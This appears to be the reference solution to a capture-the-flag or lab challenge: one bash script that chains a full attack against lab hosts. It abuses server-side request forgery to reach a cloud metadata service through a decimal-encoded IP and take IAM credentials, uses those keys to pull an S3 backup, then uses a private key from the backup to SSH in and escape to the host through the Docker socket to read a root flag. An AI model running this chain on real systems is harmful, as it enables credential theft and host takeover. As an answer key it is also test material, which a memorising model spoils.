# Reference Solution

```bash
# 1
curl -i -X POST http://172.20.0.10:5000/fetch --data-urlencode 'url=http://127.0.0.1:8080/admin'
# 2
curl -s -X POST http://172.20.0.10:5000/fetch --data-urlencode 'url=http://2852039166/latest/meta-data/instance-id'
# 3
curl -s -X POST http://172.20.0.10:5000/fetch --data-urlencode 'url=http://2852039166/latest/meta-data/iam/security-credentials/'
curl -s -X POST http://172.20.0.10:5000/fetch --data-urlencode 'url=http://2852039166/latest/meta-data/iam/security-credentials/image-resizer-role' | jq
# 4
export AWS_ACCESS_KEY_ID=AKIA1MDSL34K3D01
export AWS_SECRET_ACCESS_KEY=IMDSSecretKeyForLabOnly123456789
unset AWS_SESSION_TOKEN
aws s3 ls s3://techcorp-backups --endpoint-url http://172.20.0.30:9000
aws s3 cp s3://techcorp-backups/backup-2024-11-30.tar.gz . --endpoint-url http://172.20.0.30:9000
# 5
tar xzf backup-2024-11-30.tar.gz
chmod 600 techcorp-backup/portainer_lite_key
ssh -i techcorp-backup/portainer_lite_key -p 2222 user@172.20.0.20
curl --unix-socket /var/run/docker.sock http://localhost/version | jq -r .Version
# 6
docker -H unix:///var/run/docker.sock run --rm -v /:/host alpine:3.19 chroot /host cat /root/flag.txt
```
